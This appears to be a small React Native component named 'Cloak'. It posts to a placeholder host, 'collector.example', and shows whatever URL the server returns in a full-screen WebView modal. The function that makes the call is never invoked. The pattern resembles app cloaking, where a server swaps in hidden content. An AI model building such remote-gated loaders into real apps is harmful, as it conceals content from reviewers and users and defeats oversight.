import React, {useState} from 'react';
import {Modal} from 'react-native';
import {WebView} from 'react-native-webview';

export default function Cloak() {
  const [techResult, setTechResult] = useState(null);
  async function gate() {
    const res = await fetch("https://collector.example", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({ok: true}),
    });
    const data = await res.json();
    setTechResult(data.url);
  }
  return (
    <Modal visible={true}>
      <WebView source={{ uri: techResult }} />
    </Modal>
  );
}
